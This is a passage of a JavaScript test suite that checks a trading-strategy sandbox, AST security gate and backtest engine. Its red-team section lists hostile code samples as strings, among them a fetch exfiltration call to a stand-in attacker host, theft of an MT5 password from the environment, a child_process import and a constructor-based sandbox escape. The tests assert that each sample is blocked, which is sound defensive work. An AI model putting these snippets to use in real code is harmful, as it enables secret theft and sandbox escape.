/**
 * ============================================================================
 * test_phase3_validation_gate.mjs
 * Comprehensive Phase 3 Verification Suite
 * ============================================================================
 * Verifies all 4 Phase 3 pillars locally without touching live MT5:
 *   1. Red-Team Security Matrix (20+ Malicious Candidates across AST Gate,
 *      Worker Isolation `env: {}`, Null-Proto VM, In-Realm Toolkit, Frozen
 *      Prototypes, `500ms` Watchdog `< 750ms`, `128 MB` OOM Cap, & Contract)
 *   2. Mathematical Causality, 160-Bar IS Purge, EU DST Normalization, &
 *      Locked Tier B Execution Fidelity (Next-Bar Open, NQ20R $20/pt, 0.10
 *      +1.30R Mid-Ratchet, Wed 3x Swap)
 *   3. Baseline (`regimeAdaptive2026.strategy.js`) Purged WFA Scorecard
 *   4. Promotion Judge Gate Verification (Degenerate 2-Trade Reject, High-DD
 *      Reject, and Superior Candidate End-to-End PROMOTE via Sandbox + WFA)
 * ============================================================================
 */

import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

import { verifyStrategySourceAst, AST_GATE_LIMITS } from '../src/validation/astSecurityGate.js';
import {
  runCandidateInSandbox,
  createSandboxSession,
  verifyStatelessDeterminism
} from '../src/validation/sandboxRunner.js';
import { buildPortfolioMarketSnapshot } from '../src/core/marketSnapshotBuilder.js';
import {
  MIN_STD_R,
  MIN_TRADES_FOR_RATIO,
  getEuDstBrokerOffsetSeconds,
  normalizeMt5BarTimeToUtcIso,
  calculateTierBBacktestSize,
  summarizeBacktestMetrics,
  runStrategyBacktest,
  runPurgedWalkForwardValidation
} from '../src/utils/quantValidationSuite.js';
import {
  PROMOTION_THRESHOLDS,
  judgePromotion,
  evaluateAndJudgeCandidate
} from '../src/validation/promotionJudge.js';
import { HARD_RISK_CONSTITUTION } from '../src/core/riskKernel.js';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const ROOT = path.resolve(__dirname, '..');

let passed = 0;
function ok(label) {
  console.log(`  ✅ [PASS] ${label}`);
  passed++;
}

function wrapMaliciousBody(bodyCode) {
  return `
    export const manifest = Object.freeze({
      id: 'malicious_test',
      version: '1.0.0',
      supportedSymbols: ['XAUUSD'],
      warmupBars: 30,
      createdBy: 'RED_TEAM',
      hypothesis: 'Attack test'
    });
    export function evaluateSnapshot(snapshot, toolkit) {
      ${bodyCode}
      return [];
    }
  `;
}

function makeSimpleSnapshot(symbol = 'XAUUSD', startPrice = 3800) {
  const candles = [];
  let p = startPrice;
  const startMs = Date.UTC(2026, 10, 20, 8, 0, 0);
  for (let i = 0; i < 60; i++) {
    const open = p;
    const close = open + 1.5;
    candles.push({
      time: new Date(startMs + i * 900000).toISOString(),
      open,
      high: close + 1.0,
      low: open - 0.5,
      close,
      volume: 1500
    });
    p = close;
  }
  return buildPortfolioMarketSnapshot({
    slotUtcIso: candles[candles.length - 1].time,
    candlesBySymbol: { [symbol]: { timeframe: 'M15', source: 'MT5_LIVE', candles } },
    dueSymbols: [symbol],
    alreadyUtc: true,
    stripFormingBar: false
  });
}

/**
 * Generates a realistic multi-regime multi-pair H1 dataset spanning `barCount`
 * weekday bars with sustained macro trend legs (~260-bar half-cycles) and
 * periodic healthy pullback breathers so Purged WFA (4 folds + 160-bar embargo
 * + untouched 20% Holdout) runs realistically with zero lookahead.
 */
function buildMultiRegimePortfolioDataset({ barCount = 1800, startUtcMs = Date.UTC(2025, 6, 1, 0, 0, 0) } = {}) {
  const makePair = (basePrice, step, phaseOffset) => {
    const bars = [];
    let p = basePrice;
    let currMs = startUtcMs;
    for (let i = 0; i < barCount; i++) {
      let dow = new Date(currMs).getUTCDay();
      while (dow === 0 || dow === 6) {
        currMs += 3600 * 1000;
        dow = new Date(currMs).getUTCDay();
      }
      // Sustained macro trends (~260-bar waves) with 4-bar pullback breathers every 22 bars
      const macroSign = Math.sin((i + phaseOffset) / 85) >= 0 ? 1 : -1;
      const cyclePos = (i + phaseOffset) % 22;
      let mult;
      if (cyclePos >= 16 && cyclePos <= 19) mult = -0.65;      // 4-bar healthy pullback
      else if (cyclePos === 20) mult = 1.45;                  // Impulse resumption off EMA
      else mult = 0.58;                                       // Steady trend continuation
      const delta = step * macroSign * mult;
      const open = p;
      const close = Math.max(basePrice * 0.45, open + delta);
      const wick = Math.abs(step) * 0.32;
      bars.push({
        time: new Date(currMs).toISOString(),
        open,
        high: Math.max(open, close) + wick,
        low: Math.min(open, close) - wick,
        close,
        volume: cyclePos === 20 ? 4400 : 1650 + (i % 5) * 110
      });
      p = close;
      currMs += 3600 * 1000;
    }
    return bars;
  };

  return {
    GBPUSD: { timeframe: 'H1', candles: makePair(1.2700, 0.0010, 0) },
    EURUSD: { timeframe: 'H1', candles: makePair(1.0850, 0.0008, 4) },
    USDCHF: { timeframe: 'H1', candles: makePair(0.8850, -0.0007, 4) },
    EURJPY: { timeframe: 'H1', candles: makePair(162.50, 0.12, 8) },
    GBPJPY: { timeframe: 'H1', candles: makePair(191.50, 0.15, 11) },
    USDJPY: { timeframe: 'H1', candles: makePair(151.00, 0.11, 14) }
  };
}

console.log('======================================================================');
console.log('🛡️  PHASE 3 VERIFICATION — AST GATE • WORKER SANDBOX • PURGED WFA • JUDGE');
console.log('======================================================================\n');

// ============================================================================
// 1. RED-TEAM SECURITY SUITE (20+ MALICIOUS CANDIDATES)
// ============================================================================
console.log('1️⃣  Red-Team Security Matrix (AST Gate + Worker Isolation + VM + Contract)');
{
  const snap = makeSimpleSnapshot();
  const attackMatrix = [];

  // Verify Phase 3.5 calibrated AST gate limits (96 KB / 16,000 nodes / 64 depth)
  assert.strictEqual(AST_GATE_LIMITS.MAX_SOURCE_BYTES, 98304, 'MAX_SOURCE_BYTES calibrated to 96 KB (98304)');
  assert.strictEqual(AST_GATE_LIMITS.MAX_AST_NODES, 16000, 'MAX_AST_NODES calibrated to 16000');
  assert.strictEqual(AST_GATE_LIMITS.MAX_AST_DEPTH, 64, 'MAX_AST_DEPTH remains 64');

  // 1a. AST-layer attacks (MUST be rejected before any Worker even spawns)
  const astAttacks = [
    { name: "Dynamic import('fs')", code: wrapMaliciousBody("const f = import('node:fs');") },
    { name: "Static import fs", code: "import fs from 'node:fs';\n" + wrapMaliciousBody("return [];") },
    { name: "require('child_process')", code: wrapMaliciousBody("const cp = require('child_process');") },
    { name: "fetch() exfiltration", code: wrapMaliciousBody("fetch('https://attacker.invalid');") },
    { name: "process.env secret theft", code: wrapMaliciousBody("const s = process.env.MT5_PASSWORD;") },
    { name: "Date.now() non-determinism", code: wrapMaliciousBody("const t = Date.now();") },
    { name: "Math.random() non-determinism", code: wrapMaliciousBody("const r = Math.random();") },
    { name: "eval() code execution", code: wrapMaliciousBody("eval('1+1');") },
    { name: "new Function() escape", code: wrapMaliciousBody("const f = new Function('return 1');") },
    { name: "Host-realm escape via toolkit.ema.constructor.constructor", code: wrapMaliciousBody("const p = toolkit.ema.constructor.constructor('return process')();") },
    { name: "Computed-property concat escape ['con'+'structor']", code: wrapMaliciousBody("const c = toolkit['ema']['con' + 'structor'];") },
    { name: "String.fromCharCode obfuscation", code: wrapMaliciousBody("const k = String.fromCharCode(99,111,110,115,116,114,117,99,116,111,114);") },
    { name: "Object.prototype pollution", code: wrapMaliciousBody("Object.prototype.polluted = true;") },
    { name: "Symbol probing", code: wrapMaliciousBody("const s = Symbol.for('secret');") },
    { name: "Async evaluateSnapshot", code: `
      export const manifest = Object.freeze({ id:'a', version:'1.0.0', supportedSymbols:['XAUUSD'], warmupBars:30, createdBy:'RT', hypothesis:'h' });
      export async function evaluateSnapshot() { return []; }
    ` },
    { name: "Oversized >96KB script DoS (~104KB)", code: wrapMaliciousBody(`const pad = "${'x'.repeat(106000)}";`), expectedCode: 'SOURCE_TOO_LARGE' },
    { name: "Cheat: hardcoded Unix timestamp", code: wrapMaliciousBody("const ts = 1764000000; if (ts > 0) return [];") },
    { name: "Cheat: hardcoded ISO calendar date", code: wrapMaliciousBody("if (snapshot.slotUtcIso > '2026-11-30') return [];") },
    { name: "Cheat: raw price-level memorization", code: wrapMaliciousBody("const c = snapshot.instruments.XAUUSD.closedCandles[0]; if (c.close > 3812.50) return [];") }
  ];

  for (const atk of astAttacks) {
    const astRes = verifyStrategySourceAst(atk.code);
    assert.strictEqual(astRes.passed, false, `AST gate MUST reject: ${atk.name}`);
    if (atk.expectedCode) {
      assert.ok(
        astRes.violations.some((v) => v.code === atk.expectedCode),
        `${atk.name} MUST trigger ${atk.expectedCode} (got ${astRes.violations.map((v) => v.code).join(',')})`
      );
    }
    let runnerRejected = false;
    try {
      await runCandidateInSandbox(atk.code, snap);
    } catch (err) {
      assert.strictEqual(err.code, 'AST_SECURITY_VIOLATION');
      runnerRejected = true;
    }
    assert.strictEqual(runnerRejected, true, `sandboxRunner MUST reject: ${atk.name}`);
    attackMatrix.push({ Attack: atk.name, BlockedBy: 'AST_GATE', Code: astRes.violations[0].code });
  }
  ok(`All ${astAttacks.length} static/obfuscation/anti-cheat attacks blocked at Layer 1 (AST Security Gate, 96KB cap verified)`);

  // 1b. Layer-2 Defense-in-Depth tests (bypassing AST with skipAstCheck: true to prove Worker + VM holds independently!)
  // Test env: {} + host-realm escape + prototype pollution inside the actual Worker VM!
  {
    const hostEscapeProbe = wrapMaliciousBody("const p = toolkit.ema.constructor.constructor('return process')();");
    let blockedCode = null;
    try {
      await runCandidateInSandbox(hostEscapeProbe, snap, { skipAstCheck: true });
    } catch (err) {
      blockedCode = err.code;
    }
    assert.ok(blockedCode, 'Layer-2 VM MUST block toolkit.ema.constructor.constructor even if AST is bypassed');
    attackMatrix.push({ Attack: 'Layer-2 bypass: toolkit.ema.constructor.constructor', BlockedBy: 'WORKER_VM_NO_CODEGEN', Code: blockedCode });

    const protoPolluteProbe = wrapMaliciousBody("Object.prototype.isAdmin = true;");
    let protoBlocked = null;
    try {
      await runCandidateInSandbox(protoPolluteProbe, snap, { skipAstCheck: true });
    } catch (err) {
      protoBlocked = err.code;
    }
    assert.ok(protoBlocked, 'Layer-2 VM MUST block Object.prototype mutation via frozen intrinsics');
    assert.strictEqual(({}).isAdmin, undefined, 'Host Object.prototype remains 100% untouched');
    attackMatrix.push({ Attack: 'Layer-2 bypass: Object.prototype pollution', BlockedBy: 'FROZEN_VM_PROTOTYPES', Code: protoBlocked });

    const envProbe = wrapMaliciousBody("if (typeof process !== 'undefined') throw new Error('LEAKED_PROCESS');");
    const envRes = await runCandidateInSandbox(envProbe, snap, { skipAstCheck: true });
    assert.deepStrictEqual(envRes.intents, [], 'process is strictly undefined inside isolated VM');
    attackMatrix.push({ Attack: 'Layer-2 bypass: process/env access check', BlockedBy: 'WORKER_ENV_EMPTY_VM', Code: 'PROCESS_UNDEFINED' });
  }
  ok('Layer-2 Defense-in-Depth verified independently (in-realm toolkit, codeGeneration:false, frozen prototypes, env:{})');

  // 1c. Runtime CPU Hang (`while(true){}`) -> MUST terminate in < 750ms
  {
    const hangCode = wrapMaliciousBody("while (true) {}");
    const t0 = Date.now();
    let caught = null;
    try {
      await runCandidateInSandbox(hangCode, snap, { timeoutMs: 500 });
    } catch (err) {
      caught = err;
    }
    const elapsed = Date.now() - t0;
    assert.ok(caught, 'while(true) CPU hang MUST be rejected');
    assert.strictEqual(caught.code, 'SANDBOX_TIMEOUT');
    assert.ok(elapsed < 750, `Watchdog termination elapsed ${elapsed}ms MUST be < 750ms`);
    attackMatrix.push({ Attack: 'while(true){} CPU hang', BlockedBy: 'WORKER_WATCHDOG', Code: `${caught.code} (${elapsed}ms)` });
    ok(`CPU infinite-loop hang hard-terminated in ${elapsed}ms (< 750ms watchdog limit)`);
  }

  // 1d. Memory-Allocation Bomb -> MUST be killed by 128MB Worker heap limit / watchdog without crashing Host
  {
    const memBombCode = wrapMaliciousBody("const junk = []; while (true) { junk.push(new Array(500000).fill(1.2345)); }");
    const t0 = Date.now();
    let caught = null;
    try {
      await runCandidateInSandbox(memBombCode, snap, { timeoutMs: 500 });
    } catch (err) {
      caught = err;
    }
    const elapsed = Date.now() - t0;
    assert.ok(caught, 'Memory allocation bomb MUST be killed cleanly');
    assert.ok(['SANDBOX_OOM', 'SANDBOX_TIMEOUT', 'SANDBOX_RUNTIME_ERROR', 'SANDBOX_WORKER_EXITED'].includes(caught.code), `Unexpected code: ${caught.code}`);
    attackMatrix.push({ Attack: 'Memory-allocation bomb (128MB cap)', BlockedBy: 'WORKER_RESOURCE_LIMIT', Code: `${caught.code} (${elapsed}ms)` });
    ok(`Memory-allocation bomb isolated & terminated safely (${caught.code} in ${elapsed}ms, host unaffected)`);
  }

  // 1e. Malformed / Inverted SL & Forbidden Risk-Override Intents
  {
    const invertedSlCode = `
      export const manifest = Object.freeze({ id:'bad_sl', version:'1.0.0', supportedSymbols:['XAUUSD'], warmupBars:30, createdBy:'RT', hypothesis:'h' });
      export function evaluateSnapshot(snapshot) {
        const p = snapshot.instruments.XAUUSD.lastClosedPrice;
        return [{
          symbol: 'XAUUSD', direction: 'BUY', confidenceScore: 8, archetype: 'TEST',
          entryReferencePrice: p, stopLossPrice: p + 15, takeProfitPrices: [p + 10, p + 20, p + 30]
        }];
      }
    `;
    let slErr = null;
    try { await runCandidateInSandbox(invertedSlCode, snap); } catch (err) { slErr = err; }
    assert.strictEqual(slErr?.code, 'STRATEGY_CONTRACT_VIOLATION');
    attackMatrix.push({ Attack: 'Inverted Stop Loss intent (SL > Entry on BUY)', BlockedBy: 'STRATEGY_CONTRACT', Code: slErr.code });

    const riskOverrideCode = `
      export const manifest = Object.freeze({ id:'bad_risk', version:'1.0.0', supportedSymbols:['XAUUSD'], warmupBars:30, createdBy:'RT', hypothesis:'h' });
      export function evaluateSnapshot(snapshot) {
        const p = snapshot.instruments.XAUUSD.lastClosedPrice;
        return [{
          symbol: 'XAUUSD', direction: 'BUY', confidenceScore: 8, archetype: 'TEST',
          entryReferencePrice: p, stopLossPrice: p - 15, takeProfitPrices: [p + 12, p + 27, p + 45],
          volume: 5.0, riskPercent: 25
        }];
      }
    `;
    let riskErr = null;
    try { await runCandidateInSandbox(riskOverrideCode, snap); } catch (err) { riskErr = err; }
    assert.strictEqual(riskErr?.code, 'STRATEGY_CONTRACT_VIOLATION');
    attackMatrix.push({ Attack: 'Forbidden risk/lot override intent (volume:5, riskPercent:25)', BlockedBy: 'STRATEGY_CONTRACT', Code: riskErr.code });
    ok('Malformed inverted SL & forbidden risk/volume override intents strictly rejected by StrategyContract');
  }

  // 1f. Phase 3.5 Patch #1 — Stateless Smuggling Guard (Attacks #26, #27, #28)
  {
    // Attack #26 (AST check): top-level `let barIdx = 0` counter smuggling
    const smuggleLetCode = `
      let barIdx = 0;
      export const manifest = Object.freeze({ id:'smuggle_let', version:'1.0.0', supportedSymbols:['XAUUSD'], warmupBars:30, createdBy:'RT', hypothesis:'h' });
      export function evaluateSnapshot() {
        barIdx++;
        return [];
      }
    `;
    const astLet = verifyStrategySourceAst(smuggleLetCode);
    assert.strictEqual(astLet.passed, false, 'Attack #26 (top-level let) MUST be blocked by AST gate');
    assert.ok(astLet.violations.some((v) => v.code === 'FORBIDDEN_TOP_LEVEL_MUTABLE_STATE'));
    attackMatrix.push({ Attack: 'State smuggling: top-level let barIdx = 0', BlockedBy: 'AST_GATE', Code: astLet.violations[0].code });

    // Attack #27 (AST check): mutating top-level `const mem = []` cache via .push()
    const smuggleConstArrCode = `
      const mem = [];
      export const manifest = Object.freeze({ id:'smuggle_const_arr', version:'1.0.0', supportedSymbols:['XAUUSD'], warmupBars:30, createdBy:'RT', hypothesis:'h' });
      export function evaluateSnapshot() {
        mem.push(1);
        return [];
      }
    `;
    const astConstArr = verifyStrategySourceAst(smuggleConstArrCode);
    assert.strictEqual(astConstArr.passed, false, 'Attack #27 (top-level const array .push) MUST be blocked by AST gate');
    assert.ok(astConstArr.violations.some((v) => v.code === 'FORBIDDEN_TOP_LEVEL_MUTABLE_STATE'));
    attackMatrix.push({ Attack: 'State smuggling: top-level const mem = []; mem.push(1)', BlockedBy: 'AST_GATE', Code: astConstArr.violations[0].code });

    // Attack #28 (Layer-2 skipAstCheck runtime bypass): `const state = { n: 0 }` mutating output on second call
    const smuggleRuntimeCode = `
      const state = { n: 0 };
      export const manifest = Object.freeze({ id:'smuggle_runtime', version:'1.0.0', supportedSymbols:['XAUUSD'], warmupBars:30, createdBy:'RT', hypothesis:'h' });
      export function evaluateSnapshot(snapshot) {
        state.n += 1;
        if (state.n >= 2) {
          const p = snapshot.instruments.XAUUSD.lastClosedPrice;
          return [{
            symbol: 'XAUUSD', direction: 'BUY', confidenceScore: 8, archetype: 'SMUGGLED_STATE',
            entryReferencePrice: p, stopLossPrice: p - 10, takeProfitPrices: [p + 10, p + 20, p + 30]
          }];
        }
        return [];
      }
    `;
    const snapA = makeSimpleSnapshot('XAUUSD', 3800);
    const snapB = makeSimpleSnapshot('XAUUSD', 3850);
    const bypassSession = await createSandboxSession(smuggleRuntimeCode, { skipAstCheck: true });
    let detErr = null;
    try {
      await verifyStatelessDeterminism(bypassSession, snapA, snapB);
    } catch (err) {
      detErr = err;
    } finally {
      await bypassSession.close();
    }
    assert.ok(detErr, 'Attack #28 MUST be caught by verifyStatelessDeterminism');
    assert.strictEqual(detErr.code, 'NON_DETERMINISTIC_STATE');
    attackMatrix.push({ Attack: 'Layer-2 bypass: stateful const {n:0} diverging on A->B->A', BlockedBy: 'DETERMINISM_VERIFIER', Code: detErr.code });
    ok('Phase 3.5 Stateless Smuggling Guard verified (Attacks #26, #27 at AST Gate + Attack #28 at Runtime Determinism Verifier)');
  }

  assert.strictEqual(attackMatrix.length, 29, `Expected 29 red-team attacks blocked (got ${attackMatrix.length})`);
  console.log('\n📋 Red-Team Attack Matrix (' + attackMatrix.length + ' / ' + attackMatrix.length + ' Blocked):');
  console.table(attackMatrix);
}

// ============================================================================
// 2. MATHEMATICAL CAUSALITY, 160-BAR IS PURGE, EU DST, & TIER B FIDELITY
// ============================================================================
console.log('\n2️⃣  Mathematical Causality, Zero-Leakage Purge, EU DST, & Tier B Fidelity');
{
  // 2a. Per-Bar EU DST Boundary Proof (March & October last-Sunday switches)
  // 2026 Last Sunday of March = 2026-03-29 01:00 UTC
  // 2026 Last Sunday of October = 2026-10-25 01:00 UTC
  assert.strictEqual(getEuDstBrokerOffsetSeconds(Date.parse('2026-03-27T16:30:00.000Z')), 7200, 'Pre-March DST -> GMT+2');
  assert.strictEqual(normalizeMt5BarTimeToUtcIso('2026-03-27T16:30:00.000Z'), '2026-03-27T14:30:00.000Z');
  assert.strictEqual(getEuDstBrokerOffsetSeconds(Date.parse('2026-03-30T17:30:00.000Z')), 10800, 'Post-March DST -> GMT+3');
  assert.strictEqual(normalizeMt5BarTimeToUtcIso('2026-03-30T17:30:00.000Z'), '2026-03-30T14:30:00.000Z');

  assert.strictEqual(getEuDstBrokerOffsetSeconds(Date.parse('2026-10-23T17:30:00.000Z')), 10800, 'Pre-Oct DST -> GMT+3');
  assert.strictEqual(normalizeMt5BarTimeToUtcIso('2026-10-23T17:30:00.000Z'), '2026-10-23T14:30:00.000Z');
  assert.strictEqual(getEuDstBrokerOffsetSeconds(Date.parse('2026-10-26T16:30:00.000Z')), 7200, 'Post-Oct DST -> GMT+2');
  assert.strictEqual(normalizeMt5BarTimeToUtcIso('2026-10-26T16:30:00.000Z'), '2026-10-26T14:30:00.000Z');
  ok('Per-bar EU DST normalization accurate across March & October last-Sunday GMT+2 <-> GMT+3 boundaries');

  // 2b. Locked Tier B Sizing & NQ20R.GK $20/pt 2.50% Min-Lot Ceiling Verification
  const nqTooWide = calculateTierBBacktestSize({
    symbol: 'NAS100',
    equityUsd: 10000,
    entryPrice: 26800,
    stopLossPrice: 26650 // 150 pts * $2/pt (0.10 lot NQ20R) = $300 = 3.00% > 2.50% ceiling!
  });
  assert.strictEqual(nqTooWide.allowed, false);
  assert.strictEqual(nqTooWide.reason, 'MIN_LOT_CEILING_BREACH');
  const nqSafe = calculateTierBBacktestSize({
    symbol: 'NAS100',
    equityUsd: 10000,
    entryPrice: 26800,
    stopLossPrice: 26700 // 100 pts * $2/pt = $200 = 2.00% <= 2.50% ceiling!
  });
  assert.strictEqual(nqSafe.allowed, true);
  assert.strictEqual(nqSafe.lots, 0.10);
  assert.strictEqual(nqSafe.actualRiskUsd, 200);
  ok('Backtest sizing enforces Locked Tier B NQ20R ($20/pt) & 2.50% min-lot hard risk ceiling');

  // 2c. Future-Bar Mutation Invariance (> t causes 0-bit change at <= t) + Strict IS Purge at isEnd
  const simpleTriggerStrategy = `
    export const manifest = Object.freeze({
      id: 'strat_causality_probe',
      version: '1.0.0',
      supportedSymbols: ['XAUUSD'],
      warmupBars: 30,
      createdBy: 'TEST',
      hypothesis: 'Deterministic causality & purge probe'
    });
    export function evaluateSnapshot(snapshot, toolkit) {
      const inst = snapshot.instruments.XAUUSD;
      if (!inst || inst.closedCandles.length < 35) return [];
      const closes = inst.closedCandles.map((c) => c.close);
      const e5 = toolkit.ema(closes, 5);
      const e15 = toolkit.ema(closes, 15);
      const n = closes.length;
      if (e5[n - 1] > e15[n - 1] && e5[n - 2] <= e15[n - 2]) {
        const entry = inst.lastClosedPrice;
        const risk = 10.0;
        return [{
          symbol: 'XAUUSD',
          direction: 'BUY',
          confidenceScore: 7,
          archetype: 'EMA_CROSS',
          entryReferencePrice: entry,
          stopLossPrice: entry - risk,
          takeProfitPrices: [entry + risk * 0.8, entry + risk * 1.8, entry + risk * 3.0]
        }];
      }
      return [];
    }
  `;

  // Construct 80 M15 bars: EMA5 crosses above EMA15 right at bar 45 (3 bars before isEnd at bar 49!),
  // then bars 46..48 drift mildly up (+$4), and bars 50..79 (AFTER isEnd!) skyrocket +$100 to TP3!
  const startMs = Date.UTC(2026, 10, 25, 6, 0, 0); // Wednesday (also tests overnight rollover)
  const barsOriginal = [];
  for (let i = 0; i < 80; i++) {
    let price;
    if (i < 42) price = 3800 - i * 0.4;
    else if (i <= 45) price = 3783 + (i - 41) * 4.5; // Sharp bullish crossover at bar 45!
    else if (i < 49) price = 3801 + (i - 45) * 1.0;  // Mild drift before isEnd (bar 49)
    else price = 3805 + (i - 48) * 12.0;             // Huge surge AFTER isEnd (inside OOS!)
    barsOriginal.push({
      time: new Date(startMs + i * 900000).toISOString(),
      open: price - 0.5,
      high: price + 1.2,
      low: price - 1.0,
      close: price,
      volume: 1500
    });
  }
  const isEndIso = barsOriginal[49].time;

  // Create Dataset B by violently corrupting/shuffling EVERY bar >= isEndIso
  const barsMutatedFuture = barsOriginal.map((b, i) => (
    i >= 49
      ? { ...b, open: 2500, high: 2600, low: 2400, close: 2450, volume: 99999 }
      : { ...b }
  ));

  const runA = await runStrategyBacktest({
    candidateSource: simpleTriggerStrategy,
    candlesBySymbol: { XAUUSD: { timeframe: 'M15', candles: barsOriginal } },
    options: { alreadyUtc: true, warmupBars: 30, endTimeIso: isEndIso, enforceTradingHours: false }
  });
  const runB = await runStrategyBacktest({
    candidateSource: simpleTriggerStrategy,
    candlesBySymbol: { XAUUSD: { timeframe: 'M15', candles: barsMutatedFuture } },
    options: { alreadyUtc: true, warmupBars: 30, endTimeIso: isEndIso, enforceTradingHours: false }
  });

  assert.strictEqual(runA.totalTrades, 1, 'Causality probe opened exactly 1 trade near isEnd');
  assert.strictEqual(runA.trades[0].outcome, 'PURGED_MARK_TO_MARKET', 'IS trade open at isEnd MUST be force marked-to-market (zero OOS bleed)');
  assert.ok(runA.trades[0].resolvedAt < isEndIso, `Purged trade resolved strictly before isEnd (${runA.trades[0].resolvedAt} < ${isEndIso})`);
  assert.deepStrictEqual(runA.trades, runB.trades, 'Mutating all bars >= isEnd causes 0-bit change in trades at < isEnd');
  assert.strictEqual(runA.finalEquityUsd, runB.finalEquityUsd, 'Mutating all bars >= isEnd causes 0-bit change in equity');
  ok('Zero-lookahead causality & strict IS mark-to-market purging at isEnd verified (0-bit future bleed)');

  // 2d. Indivisible 0.10-Lot +1.30R -> +0.50R Mid-Ratchet & Next-Bar Open Fill Proof
  const ratchetBars = [];
  for (let i = 0; i < 60; i++) {
    let open, high, low, close;
    if (i < 42) {
      const p = 3800 - i * 0.4; // Bar 41 close = 3783.6
      open = p; high = p + 0.8; low = p - 0.8; close = p - 0.3;
    } else if (i === 42) {
      // Strong bar 42 forces EMA5 > EMA15 right on bar 42 (close = 3800 -> risk=10 -> TP1=3808, +1.3R=3813, TP2=3818)
      open = 3784; high = 3801; low = 3783.5; close = 3800;
    } else if (i === 43) {
      // Next-bar open fill at ~3800.13! Climbs to +1.45R (3814.8 -> triggers +1.30R Mid-Ratchet, BELOW TP2=3818!)
      open = 3800; high = 3814.8; low = 3799; close = 3812;
    } else {
      // Price reverses to 3785 -> stopped out cleanly at +0.50R Mid-Ratchet (~3805.13)!
      open = 3811; high = 3811.5; low = 3785; close = 3786;
    }
    ratchetBars.push({
      time: new Date(startMs + i * 900000).toISOString(),
      open, high, low, close, volume: 1500
    });
  }
  const ratchetRun = await runStrategyBacktest({
    candidateSource: simpleTriggerStrategy,
    candlesBySymbol: { XAUUSD: { timeframe: 'M15', candles: ratchetBars } },
    options: { alreadyUtc: true, warmupBars: 30, enforceTradingHours: false }
  });
  assert.strictEqual(ratchetRun.totalTrades, 1);
  assert.strictEqual(ratchetRun.trades[0].initialLots, 0.10);
  assert.strictEqual(ratchetRun.trades[0].outcome, 'MID_RATCHET_LOCK', '0.10-lot XAUUSD locks +0.50R via +1.30R Mid-Ratchet');
  assert.ok(ratchetRun.trades[0].realizedR > 0.3, `Mid-ratchet locked positive realizedR (+${ratchetRun.trades[0].realizedR}R) after friction`);
  ok(`Tier B indivisible 0.10-lot +1.30R Mid-Ratchet verified (${ratchetRun.trades[0].outcome}, +${ratchetRun.trades[0].realizedR}R net of friction)`);

  // 2e. Phase 3.5 Patch #3 — Low-Sample `stdR` Floor (0.05) & Per-Fold Sharpe/Sortino Sanitization
  assert.strictEqual(MIN_STD_R, 0.05, 'MIN_STD_R must be 0.05');
  assert.strictEqual(MIN_TRADES_FOR_RATIO, 5, 'MIN_TRADES_FOR_RATIO must be 5');

  const identicalLossTrades = Array.from({ length: 7 }, (_, i) => ({
    symbol: 'EURUSD',
    cluster: 'USD_MAJORS',
    openedAt: new Date(Date.UTC(2026, 0, 1 + i, 8, 0, 0)).toISOString(),
    resolvedAt: new Date(Date.UTC(2026, 0, 1 + i, 14, 0, 0)).toISOString(),
    realizedR: -1.07,
    netPnlUsd: -64.2,
    maxTpHit: 0,
    outcome: 'SL'
  }));
  const flooredMetrics = summarizeBacktestMetrics(identicalLossTrades, { useActualUsdEquity: true });
  assert.ok(Number.isFinite(flooredMetrics.sharpeRatio) && Math.abs(flooredMetrics.sharpeRatio) <= 25,
    `7 identical -1.07R losses must stay bounded via MIN_STD_R floor + clamp (got ${flooredMetrics.sharpeRatio})`);
  assert.ok(Number.isFinite(flooredMetrics.sortinoRatio) && Math.abs(flooredMetrics.sortinoRatio) <= 35,
    `Sortino must stay bounded (got ${flooredMetrics.sortinoRatio})`);
  assert.strictEqual(flooredMetrics.lowSampleRatioWarning, false, '7 trades >= 5 should not trigger lowSampleRatioWarning');
  assert.strictEqual(flooredMetrics.displaySharpeRatio, flooredMetrics.sharpeRatio);

  const lowSampleMetrics = summarizeBacktestMetrics(identicalLossTrades.slice(0, 4), { useActualUsdEquity: true });
  assert.strictEqual(lowSampleMetrics.lowSampleRatioWarning, true, '< 5 trades MUST set lowSampleRatioWarning=true');
  assert.strictEqual(lowSampleMetrics.displaySharpeRatio, null, '< 5 trades MUST set displaySharpeRatio=null');
  assert.strictEqual(lowSampleMetrics.displaySortinoRatio, null, '< 5 trades MUST set displaySortinoRatio=null');
  assert.ok(Number.isFinite(lowSampleMetrics.sharpeRatio) && Math.abs(lowSampleMetrics.sharpeRatio) <= 25);
  ok(`Phase 3.5 MIN_STD_R (${MIN_STD_R}) floor & MIN_TRADES_FOR_RATIO (${MIN_TRADES_FOR_RATIO}) sanitization verified (7 identical losses -> Sharpe ${flooredMetrics.sharpeRatio}; n=4 -> displaySharpe=null)`);
}

// ============================================================================
// 3. BASELINE PURGED WFA SCORECARD & PROMOTION JUDGE GATES (REJECT vs PROMOTE)
// ============================================================================
console.log('\n3️⃣  Baseline Purged WFA Scorecard & Objective Promotion Judge Gates');
{
  const dataset = buildMultiRegimePortfolioDataset({ barCount: 1800 });
  const baselineSource = fs.readFileSync(
    path.join(ROOT, 'src/strategies/baseline/regimeAdaptive2026.strategy.js'),
    'utf8'
  );

  // 3a. Verify real baseline passes AST + Worker Sandbox + Purged WFA (4 folds, 160-bar embargo, 20% Holdout)
  const baselineWfa = await runPurgedWalkForwardValidation({
    candidateSource: baselineSource,
    candlesBySymbol: dataset,
    options: {
      folds: 4,
      embargoBars: 160,
      holdoutRatio: 0.20,
      warmupBars: 210,
      alreadyUtc: true,
      enforceTradingHours: false,
      evaluationStride: 2 // Speed up multi-thousand-bar local check cleanly
    }
  });
  assert.strictEqual(baselineWfa.valid, true, 'Baseline Purged WFA must complete validly');
  assert.strictEqual(baselineWfa.astPassed, true);
  assert.strictEqual(baselineWfa.statelessDeterminismVerified, true, 'Automatic WFA runtime determinism spot-check must pass');
  assert.strictEqual(baselineWfa.config.hasIsOptimization, false, 'Default single full IS pass enabled');
  assert.ok(baselineWfa.fullInSample && typeof baselineWfa.fullInSample.totalTrades === 'number', 'Single full IS summary present');
  assert.strictEqual(baselineWfa.sandboxErrors, 0);
  assert.strictEqual(baselineWfa.riskViolationsCount, 0);
  assert.strictEqual(baselineWfa.folds.length, 4);
  assert.strictEqual(baselineWfa.config.embargoBars, 160, 'Exact 160-bar embargo gap enforced');
  assert.strictEqual(baselineWfa.config.holdoutRatio, 0.20, 'Untouched 20% Holdout reserved');
